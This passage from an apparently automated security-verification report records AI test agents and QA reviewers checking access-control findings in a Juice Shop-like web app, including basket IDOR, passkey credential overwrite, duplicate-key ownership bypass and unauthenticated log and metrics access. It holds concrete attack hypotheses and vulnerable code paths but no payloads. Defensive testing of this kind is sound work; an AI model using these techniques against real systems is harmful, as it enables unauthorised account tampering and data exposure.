Prerequisite read: GET /rest/basket, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/3, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 10 (observed). Direct PUT to an existing basket path was refused by the write-policy guard (VER-010/VER-014), which forbids naming a pre-existing record not created by the test identity; since baskets here are pre-seeded per user rather than created via an in-test action, the cross-account write proof structure required by the contract could not be constructed.
QA interpretation from review 1. Step 6 (observed). Confirms account-1 (UserId 2) can read its own basket id 2, establishing the owner/basket id mapping used to reason about the blocked write.
QA interpretation from review 1. Step 8 (observed). Confirms account-2 (UserId 3) can read its own basket id 3; no cross-account read or write was actually exercised against this basket.
QA interpretation from review 1. Step 11 (open). Search for a basket-creation route (POST /api/Baskets) returned no matches, supporting the claim that no fresh owned basket could be created to satisfy the create-then-modify proof contract.
```

</details>
<details>
<summary>T-070: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-063"></a>
<details>
<summary>T-063: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/BasketItems/:id
  hypothesis: PUT /api/BasketItems/:id lacks ownership check, allowing account-2 to modify account-1's basket item
    by id
```

**Test agent's explanation** (not proof)

```text
Owner (account-1) created a BasketItem (id=10) with the marker and read it back successfully (steps 10-11), establishing the baseline needed for the write-proof. However, the budget was exhausted before the required cross-account step could be sent: PUT /api/BasketItems/10 as account-2 with second_marker, followed by the owner's re-read to check whether second_marker appears. Without that change request and the owner's confirming read, there is no evidence of account-2 successfully modifying account-1's basket item, so the IDOR claim cannot be confirmed or refuted.
```

**Other observations** (not verified)

```text
Owner's basket item creation and read-back succeeded with the finding's marker, satisfying the preparation half of the write-proof.
Remaining decision/request budget was exhausted before the cross-account PUT and owner re-read could be executed, so the core access-control comparison is missing.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 10 (observed). Owner (account-1) created BasketItem id=10 in basket 2 with marker note, establishing baseline record for the write-proof.
QA interpretation from review 1. Step 11 (observed). Owner's GET confirms the marker is present on record id=10, validating the baseline before a cross-account write attempt.
QA interpretation from review 1. Step 11 (open). No PUT /api/BasketItems/10 was ever sent as account-2 with a second_marker, and no owner re-read after that was performed, so the IDOR cross-account write proof is not completed; budget ran out first.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-060"></a>
<details>
<summary>T-060: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Derived request: POST /api/BasketItems, resolved from the source before the test. Reason: server.ts:457 registers it for a handler of routes/basketItems.ts
Derived request: PUT /api/BasketItems/:id, resolved from the source before the test. Reason: server.ts:456 registers it for a handler of routes/basketItems.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-018"></a>
<details>
<summary>T-018: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 7
  path: /rest/passkey/register-verify
  hypothesis: register-verify overwrites an existing passkey's publicKey by credentialID without checking ownership,
    letting account-1 take over account-2's credential
```

**Test agent's explanation** (not proof)

```text
The finding requires POSTing a crafted WebAuthn attestation to /rest/passkey/register-verify with a chosen credentialID matching a victim's existing passkey, so that the ceremony's cryptographic signature verifies against a legitimate authenticator keypair under verifyRegistrationResponse. None of the available tools (http_request, derive_request, read_source, plan_test) can generate a cryptographically valid WebAuthn attestation object or operate a (virtual) authenticator; there is no browser capability with WebAuthn/virtual-authenticator support exposed to this session, and custom low-level crypto operations are out of scope for the tool set. Without a valid attestation, any register-verify call fails at the verifyRegistrationResponse step (400 not verified) before reaching the vulnerable overwrite logic at line 142, so no request can exercise or disprove the ownership-check bypass. Source review (steps 1, 8, 10) confirms the vulnerable code path (existing.publicKey = publicKey without an owner/UserId check), but this is static evidence only, not an executed proof. The declared plan (step 7) was accepted but could not be exercised because the owner's registration write requires an attestation the available tools cannot produce; this is a missing prerequisite/capability, not a negative result establishing the absence of the vulnerability.
```

**Other observations** (not verified)

```text
Source at routes/passkey.ts lines 134-140 shows registerVerify's existing-credential branch sets existing.publicKey = publicKey without comparing existing.UserId to the requesting user.id, matching the finding's description.
No tool available in this session can construct a valid WebAuthn attestation or drive a virtual authenticator ceremony, so the write needed to prove or disprove the exploit (register-verify with a victim's credentialID and attacker's own valid attestation) cannot be executed.
login-options (server.ts:509) was confirmed as a legitimate evidenced route for obtaining a victim's credentialID (step 6), but this alone does not demonstrate the overwrite since the follow-on register-verify call cannot be completed without a working attestation.
Derived request: POST /rest/passkey/login-options, resolved from the source for the write the agent sends or names. Reason: server.ts:509 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms registerVerify finds existing passkey by credentialID only and overwrites publicKey without any owner/UserId comparison, matching the finding.
QA interpretation from review 1. Step 5 (open). login-options request was refused by the test harness as out of scope for this finding's accepted plan, leaving victim credentialID discovery unperformed.
QA interpretation from review 2. Step 1 (observed). Source confirms register-verify finds existing passkey by credentialID only and overwrites publicKey without an owner/UserId comparison, matching the finding.
QA interpretation from review 2. Step 5 (observed). Direct http_request to login-options was refused by the Verifier as out-of-scope for this finding's proof contract, confirming only register-verify writes are permitted as the owner.
QA interpretation from review 2. Step 7 (open). Access-control plan_test was accepted but could not be completed because producing a valid WebAuthn attestation (required to pass verifyRegistrationResponse before reaching the vulnerable overwrite line) is outside the available action set (http_request/derive_request/read_source/etc.), leaving the exploit path unexercised.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-074"></a>
<details>
<summary>T-074: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users
  hypothesis: A normal authenticated user can call GET /api/Users and receive the same full user list a privileged
    admin would see, since the route has no role check.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Response bodies were withheld by tooling policy (VER-057) and compared only by length/status in the automated experiment; no direct inspection of field-level content (e.g., password hashes) was possible within this session.
Experiment proof held: steps 2, 3, 4, 5, 6
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (observed). admin-1 GET /api/Users returns 200, length 6929.
QA interpretation from review 1. Step 3 (observed). account-1 GET /api/Users returns 200, length 6929, matching admin-1.
QA interpretation from review 1. Step 4 (observed). account-2 GET /api/Users returns 200, length 6929, matching admin-1 and account-1.
QA interpretation from review 1. Step 5 (open). Unauthenticated request is rejected with 401, but this does not confirm the content of the authenticated responses was actually the sensitive user list rather than some other equal-length payload.
QA interpretation from review 2. Step 2 (open). admin-1 GET /api/Users returned 200, length 6929, but body content withheld, so it is unconfirmed this is actually a full multi-user list with credential fields.
QA interpretation from review 2. Step 3 (open). account-1 GET /api/Users returned 200, length 6929 matching admin-1, but body content was withheld in both the original request and subsequent read_response attempts, leaving content-level equivalence unverified.
QA interpretation from review 2. Step 5 (observed). Unauthenticated GET /api/Users returned 401, establishing that authentication is required at all, which supports the authentication leg but not the role-based authorization claim.
QA interpretation from review 2. Step 9 (open). read_response for step 3 only returned the same withheld placeholder text, confirming the body content is still unavailable for independent verification.

Despite a follow-up round, the actual response bodies for admin-1, account-1 and account-2 remain withheld ('compared in code only'). The confirmation rests solely on matching status (200) and byte-length (6929) across roles plus a 401/500 control pair. Identical length does not establish that the body is actually a multi-user list containing distinct user records with credential-related fields; it could be a fixed-size error page, a single-record response, or padded content. No content-level evidence (e.g. distinct emails/ids per user, presence of a password/credential field) was produced.
Follow-up question: Can a redacted excerpt of the account-1 (non-admin) response body be shown, confirming it contains more than one distinct user record (e.g. multiple differing ids/emails) and at least one credential-related field, so that the length-only match can be upgraded to a content-based confirmation?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-082"></a>
<details>
<summary>T-082: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: Any authenticated normal user can call GET /rest/user/authentication-details and receive the same
    full user list that only admins should see.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Response bodies were withheld by the recorder; equality was established via identical content-length (8971) across all three authenticated identities, consistent with the finding's claim that the handler returns the same full user list regardless of caller privilege.
Experiment proof held: steps 2, 3, 4, 5, 6
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request correctly rejected with 401, establishing the endpoint requires some authentication.
QA interpretation from review 1. Step 2 (open). admin-1 response body withheld; only length (8971) recorded, leaving actual multi-user content unverified.
QA interpretation from review 1. Step 3 (open). account-1 response body withheld; length matches admin-1 but content equivalence (same user records) not directly confirmed.
QA interpretation from review 1. Step 4 (open). account-2 response body withheld; length matches others but content equivalence not directly confirmed.
QA interpretation from review 2. Step 2 (observed). admin-1 receives 200 with length 8971 for the target path; body withheld.
QA interpretation from review 2. Step 3 (open). account-1 receives 200 with matching length 8971, but actual JSON content was never retrieved, so whether it contains other users' records is unconfirmed.
QA interpretation from review 2. Step 5 (observed). Unauthenticated request is rejected with 401, establishing the endpoint requires authentication at minimum.
QA interpretation from review 2. Step 10 (open). Attempt to read the actual response body for step 3 returned only the placeholder withheld text, not resolving the content-verification gap.

All authenticated comparisons (steps 2-4) only show matching byte length (8971); every body was withheld. No content diff confirms account-1/account-2 actually received other users' distinct records rather than data sized identically to their own profile. The attempted read_response at step 9/10 failed to retrieve JSON content and returned only the withheld placeholder text, so this gap remains unresolved.
Follow-up question: Can the test obtain and diff the actual JSON body (e.g. via a non-withheld request or content hash per user id) for account-1 vs account-2 at /rest/user/authentication-details to confirm both see the same set of other users' records, not just matching length?

The admin-only restriction is Verifier-assumed; no declared rule or frontend guard was found, and the finding's own unknowns explicitly state the client-side restriction to admins was never examined. Nothing in this round added route-guard or policy evidence distinguishing an intended admin-only function from a general authenticated feature that unintentionally exposes other users' rows.
Follow-up question: Is there any frontend route guard, admin menu check, or documented policy showing /rest/user/authentication-details was designed as admin-only, as opposed to a general authenticated endpoint that leaks other accounts' data?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-080"></a>
<details>
<summary>T-080: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Addresss/:id
  hypothesis: 'PUT /api/Addresss/:id lacks ownership check: account-1 can overwrite account-2''s address record
    by id, demonstrated via owner marker write/read-back then cross-account overwrite.'
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-133"></a>
<details>
<summary>T-133: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /api/BasketItems
  hypothesis: Ownership check reads first BasketId key but save uses last; account-1 can add item to account-2's
    basket by duplicating BasketId keys in POST /api/BasketItems.
```

**Test agent's explanation** (not proof)

```text
The finding requires sending a raw JSON body with duplicate 'BasketId' keys so the ownership check (reading the first value) and the save (reading the last value) diverge. The http_request tool only accepts a structured json/form object, which cannot encode two keys of the same name — any object we send collapses duplicate keys into one value before transmission. We confirmed the ownership check is live and enforced for a mismatched/incorrect single BasketId (step 10: account-1 sending BasketId '1', not their own basket, got 401 'Invalid BasketId'), consistent with the source at routes/basketItems.ts:42. However, without the ability to actually submit a duplicate-key raw body, we cannot exercise the specific parsing divergence the finding describes, so the vulnerable behavior itself was never reproduced. This is a tool/capability gap, not a negative finding.
```

**Other observations** (not verified)

```text
Attempted to prepare an access-control plan with routes outside the finding's declared POST/GET /api/BasketItems; the plan was refused and we fell back to the in-scope route (steps 2-4).
Step 10 shows the ownership check rejects a BasketId that does not match the authenticated user's own basket, matching the source logic read in step 1.
No raw/duplicate-key body transmission capability is exposed by the available http_request tool (json/form only), preventing direct reproduction of the described key-confusion bug.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /api/BasketItems, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (open). Plan accepted requiring write+marker, read, cross-account change+second_marker, owner re-read, but none of these were executed afterward.
QA interpretation from review 1. Step 2 (observed). Initial plan targeting /api/Baskets/:id was refused as not matching the finding's routes.
QA interpretation from review 2. Step 10 (observed). Account-1 sending a single BasketId '1' not matching their own basket (bid=2) got 401 'Invalid BasketId', confirming the ownership check is live for a single-value BasketId, but this does not test the duplicate-key divergence the finding describes.
QA interpretation from review 2. Step 6 (open). GET /api/BasketItems shows baskets 1-3+ exist with items, establishing baseline data for a potential cross-basket write test, but no write attempt with duplicate keys was made to exploit or rule out the described divergence.

The agent still never attempted an http_request with a raw/text body parameter (as opposed to a structured json object) to see whether the tool actually rejects duplicate top-level keys, before concluding this is a tool-capability gap. Step 10 only sent a single-BasketId json object and got 401, which confirms the ownership check works for a single mismatched id but does not test or rule out the duplicate-key divergence, nor does it demonstrate the tool truly cannot send a raw duplicate-key body.
Follow-up question: Before closing as inconclusive, did you try passing a literal raw string (e.g. a 'body' or 'raw' parameter instead of 'json') containing two literal BasketId keys to POST /api/BasketItems, and what exact error or behavior did the tool return?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-131"></a>
<details>
<summary>T-131: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: declare an access-control plan using an operator-supplied test resource. Agent's claim: server.ts:399 registers POST /api/Products with only security.isAuthorized(), no admin role check. Step 8 shows unauthenticated request is rejected with 401 (requires login). Step 11 shows account-1, a plain non-admin customer, successfully creates a product (201, id 58) carrying the finding marker in name/description, proving any authenticated customer can create catalogue entries without any admin authorization check.
```

**Other observations** (not verified)

```text
Route server.ts:399 only applies security.isAuthorized(), no isAdmin or role check, confirming the CWE-285 missing authorization finding.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). Unauthenticated POST /api/Products returns 401 (negative control), confirming the route requires at least a valid bearer token.
QA interpretation from review 1. Step 11 (observed). account-1, a non-admin customer identity, successfully POSTs /api/Products and receives 201 with a newly created product (id 58) carrying the test marker in name/description, confirming that an authenticated but non-privileged role can create catalogue entries — matching the finding's claim that only isAuthorized (not an admin role check) guards the route.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-119"></a>
<details>
<summary>T-119: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding's declared variant-001 request requires setting the Authorization header as a raw custom input per the assessment's own declaration, and plan_test twice refused this access-control proof citing the 'header' capability as unavailable for this variant (steps 2-3), consuming the allowed attempts. The tools support role-based identities that attach their own Authorization automatically, but that is a different mechanism than the variant's declared raw header input, and no evidenced alternative route was available to substitute. Reading routes/dataExport.ts:33 (step 1) confirms the vulnerable logic (masked-email order lookup) exists in source, but this only supports a hypothesis, not runtime proof, and the plan_test gate for the access-control proof could not be satisfied within the tool/capability constraints declared by the finding itself. No http_request proof attempt was made because no accepted plan was ever returned to supply a marker or structured proof routes, and sending ad hoc requests without an accepted plan would not constitute the required cross-identity-contrast proof. Per instructions, a missing prerequisite (the custom-header capability) remains open rather than being treated as satisfied, so the finding cannot be confirmed or ruled out from runtime evidence.
```

**Other observations** (not verified)

```text
routes/dataExport.ts:33 matches orders by a masked (vowels->*) email with db.ordersCollection.find({email: updatedEmail}), which is not unique, supporting the described CWE-639 logic at the source level only.
plan_test for the access-control proof of variant-001 was refused twice (steps 2 and 3) because the variant declares an unavailable 'header' input capability that the test tooling cannot supply, exhausting the allowed plan attempts.
No http_request writes or reads were performed against /rest/user/data-export because no accepted plan_test returned the marker/proof structure needed for a valid cross-identity-contrast test.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (open). plan_test refused the access-control variant citing unavailable 'header' capability; it remains open whether using http_request with provisioned identities (account-1/account-2) instead of manual header injection would succeed.
QA interpretation from review 1. Step 1 (observed). Source confirms dataExport.ts:33 queries ordersCollection by a vowel-masked email derived from the authenticated user's email, establishing the query-side half of the described collision.
QA interpretation from review 2. Step 1 (observed). Source confirms dataExport.ts:33 queries orders by caller's vowel-masked email, which is not unique, matching the described collision logic.
QA interpretation from review 2. Step 2 (open). plan_test refused the access-control variant citing an unavailable 'header' capability without trying identity-based bearer auth via http_request.
QA interpretation from review 2. Step 3 (open). Second plan_test attempt also refused for the same reason, exhausting plan attempts without reaching an http_request proof.

plan_test refused citing an unavailable 'header' capability for setting Authorization, but the identities account-1/account-2 are provisioned specifically to authenticate normally via bearer tokens (per tb-2, df-012). The test never attempted http_request directly with those identities logged in, which would supply Authorization automatically without needing a literal 'header' parameter in plan_test. Declaring inconclusive without trying the identity-based route skips an available path to runtime proof.
Follow-up question: Can http_request be issued for POST /rest/user/data-export using the account-1 identity logged in normally (harness-attached Authorization), after account-2 (vowel-colliding email) has placed an order, to observe whether account-2's order appears in account-1's export?

The verification unknowns explicitly state the order-write path (how ordersCollection.email gets set) was never read, so it is unconfirmed that orders store email in the same masked/unmasked form the export query assumes. Without this, the collision premise is unverified even if the export query logic is read correctly.
Follow-up question: Can read_source be used on the order-creation code path to confirm what value is stored in ordersCollection.email, establishing whether the masking-collision scenario is actually reachable end-to-end?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-135"></a>
<details>
<summary>T-135: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/track-order/:id
  hypothesis: Order tracking returns any order by id without ownership check; account-2's order should be visible
    to account-1 and unauthenticated, but not vice versa for account-1's own order.
```

**Test agent's explanation** (not proof)

```text
Both account-1 and account-2 currently have zero orders (order-history empty for both), so no order id belonging to either account exists to test the cross-identity-contrast proof required for this access-control finding. The finding's declared route is GET /rest/track-order/:id only; no order-creation route is evidenced for this finding or its preparations, and writes are restricted to evidenced routes. Without an existing order id for a normal account, the required proof (owner sees it, unauthenticated/other account comparison) cannot be executed. This is a missing prerequisite, not a negative result.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). account-1's order-history is empty, confirming no owned order id exists to test the track-order ownership contrast.
QA interpretation from review 1. Step 5 (observed). account-2's order-history is also empty, confirming no second-account order id exists either, so the required owner-vs-other comparison cannot be executed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-136"></a>
<details>
<summary>T-136: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Recycles/:id
  hypothesis: A recycle record is readable by id without an owner check, so an unauthenticated caller or another
    account can read account-1's own recycle record.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite the owner's answered write that carries the marker. Agent's claim: GET /api/Recycles/:id applies no authorization middleware (recycles.getRecycleItem() with no isAuthorized() or ownership check, confirmed structurally and behaviorally). Steps 3-5 show that the identical recycle record (id 10) is returned byte-for-identical to its creator (account-1), to a fully unauthenticated caller, and to an unrelated account-2, proving the endpoint requires no signed-in identity at all and performs no owner check. The Recycle model stores no free-text field reflecting creator-chosen content (UserId/AddressId were null even for the owner's own creation, and quantity/isPickup/date are the only writable fields), so a marker could not be persisted in a way the response displays; this is a model limitation, not a failure of the observed access-control break, which is already demonstrated by the identical unauthenticated/cross-account reads.
```

**Other observations** (not verified)

```text
Recycle records created via POST /api/Recycles do not get UserId/AddressId populated from the authenticated session in this app version, so no text marker could be stored in the response to additionally prove cross-account ownership; the no-auth-required break is nonetheless directly observed.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). Source confirms /api/Recycles/:id is registered with only recycles.getRecycleItem(), no security.isAuthorized() or ownership check, unlike neighboring routes (Complaints, BasketItems) that do have isAuthorized().
QA interpretation from review 1. Step 8 (observed). Recycle model only persists UserId/AddressId/quantity/isPickup/date; attempts to stash a marker in address/date fields were nulled by the handler, so no free-text field could carry a verification marker through create+read.
QA interpretation from review 1. Step 3 (observed). Account-1 (owner) read of record id 10 returns identical body to steps 4 and 5.
QA interpretation from review 1. Step 5 (observed). Account-2 (unrelated authenticated user) retrieves the same record id 10 with byte-identical body to the owner's and unauthenticated reads, demonstrating no per-request authorization differentiation.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-138"></a>
<details>
<summary>T-138: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /metrics
  hypothesis: Metrics endpoint /metrics requires no authentication, exposing operational/challenge-progress data
    to unauthenticated callers equivalent to a privileged account's view.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: GET /metrics returns 200 with full operational/challenge-progress metrics content for admin-1, account-1, account-2, and without any credentials (steps 2-5). All four responses show the same Prometheus metrics structure and data (http_requests_count, juiceshop_llm_* counters, startup durations, etc.) as seen in step 5's body. This demonstrates the endpoint requires no authentication, confirming the core claim of the finding. However, the formal cross-identity-contrast proof mechanism requires byte-identical bodies between the unauthenticated request and a privileged account's request; because /metrics is a live counter endpoint, its body length and content drift slightly between any two requests regardless of identity (lengths 26385/26396/26403/26404), so strict equality can never be achieved for this endpoint even though access control is absent. The random-path control (step 6) returned a different, much smaller body (9984 bytes), confirming /metrics is a distinct, real route also reachable anonymously with the same substantial content other identities get - supporting that the lack of identical match is due to dynamic data, not an access restriction. No write or exploit was performed since this is a read-only disclosure finding.
```

**Other observations** (not verified)

```text
Experiment without proof: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). Unauthenticated GET /metrics returned 200 with full Prometheus metrics content (http_requests_count, juiceshop_llm_* counters, startup durations), matching the structure returned to admin-1, account-1, and account-2.
QA interpretation from review 1. Step 6 (observed). Control request to a random unregistered path returned a much smaller, distinct body, confirming /metrics is a genuine distinct route reachable anonymously rather than a generic catch-all response.
QA interpretation from review 1. Step 7 (open). Formal byte-identical cross-identity proof could not be satisfied because /metrics content is dynamic (counters drift between requests), which is an inherent limitation of this endpoint class rather than evidence of access control.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-047"></a>
<details>
<summary>T-047: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /support/logs/access.log
  hypothesis: Unauthenticated users can access log files served at /support/logs/:file without any session, same
    as a signed-in account.
```

**Test agent's explanation** (not proof)

```text
The access-control comparison plan was accepted for GET /support/logs/access.log, but the actual log filename uses a date-rotated suffix (logs/access.log.%DATE%) per server.ts, so the literal filename tested does not exist and all three comparison requests (signed-in, unauthenticated, random path) returned 404 with no content. This is a prerequisite/naming mismatch, not evidence against the vulnerability, but also not proof that the route exposes files without authentication. No remaining test budget to retry with the correct dated filename.
```

**Other observations** (not verified)

```text
Source at routes/logfileServer.ts confirms the route has no auth middleware and serves any file by name from logs/ without forward slashes, matching the finding's described vulnerability pattern.
server.ts:360-366 shows the real access log filename format is logs/access.log.YYYY-MM-DD, which was not tested due to budget exhaustion.
All comparison requests (steps 7,8,9) returned 404 for the guessed static filename, so no content-bearing response was obtained to compare across identities.
Experiment without proof: the request as account-1 was not answered with content
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). Source confirms serveLogFiles() has no authentication check, only a forward-slash filter, consistent with the finding's claim of unauthenticated access to /support/logs/:file.
QA interpretation from review 1. Step 8 (open). Request for /support/logs/access.log returned 404 ENOENT because no file by that exact name exists; this does not test the access-control hypothesis since the file never existed to be disclosed.
QA interpretation from review 1. Step 14 (open). Source reveals actual log filename pattern is 'logs/access.log.%DATE%' with daily rotation, meaning the test's chosen filename was not the one actually present on disk.
QA interpretation from review 2. Step 8 (observed). Both signed-in and unauthenticated requests to the guessed static filename /support/logs/access.log returned identical 404 ENOENT, showing the filename itself doesn't exist rather than confirming or refuting the auth-bypass hypothesis.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-037"></a>
<details>
<summary>T-037: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /api/BasketItems/:id
  hypothesis: PUT /api/BasketItems/:id does not verify the item belongs to caller's basket; account-1 can modify
    account-2's basket item quantity.
```

**Test agent's explanation** (not proof)

```text
Only the preparation write (POST /api/BasketItems creating a basket item for account-1) was completed before the decision budget was exhausted. The BasketItem model has no text field to carry a marker (ProductId/BasketId/quantity are all integers), so the created record could not be read back with a visible marker, and the owner's read-back, the cross-account PUT with second_marker, and the final owner re-read required by the write-proof protocol were never performed. Without those steps there is no runtime evidence that PUT /api/BasketItems/:id lets one account modify another account's basket item; source alone (routes/basketItems.ts:68-70) shows the missing ownership check but that is not proof per the rules.
```

**Other observations** (not verified)

```text
Source inspection (routes/basketItems.ts, quantityCheckBeforeBasketItemUpdate) shows the item is looked up by id only via BasketItemModel.findOne({where:{id: req.params.id}}) with no BasketId ownership comparison before applying the quantity update, consistent with the reported CWE-639, but this was not exercised at runtime due to budget exhaustion.
Basket item creation for account-1 succeeded (POST /api/BasketItems, id 9) but the model lacks any string field to carry the required marker visibly in a read-back.
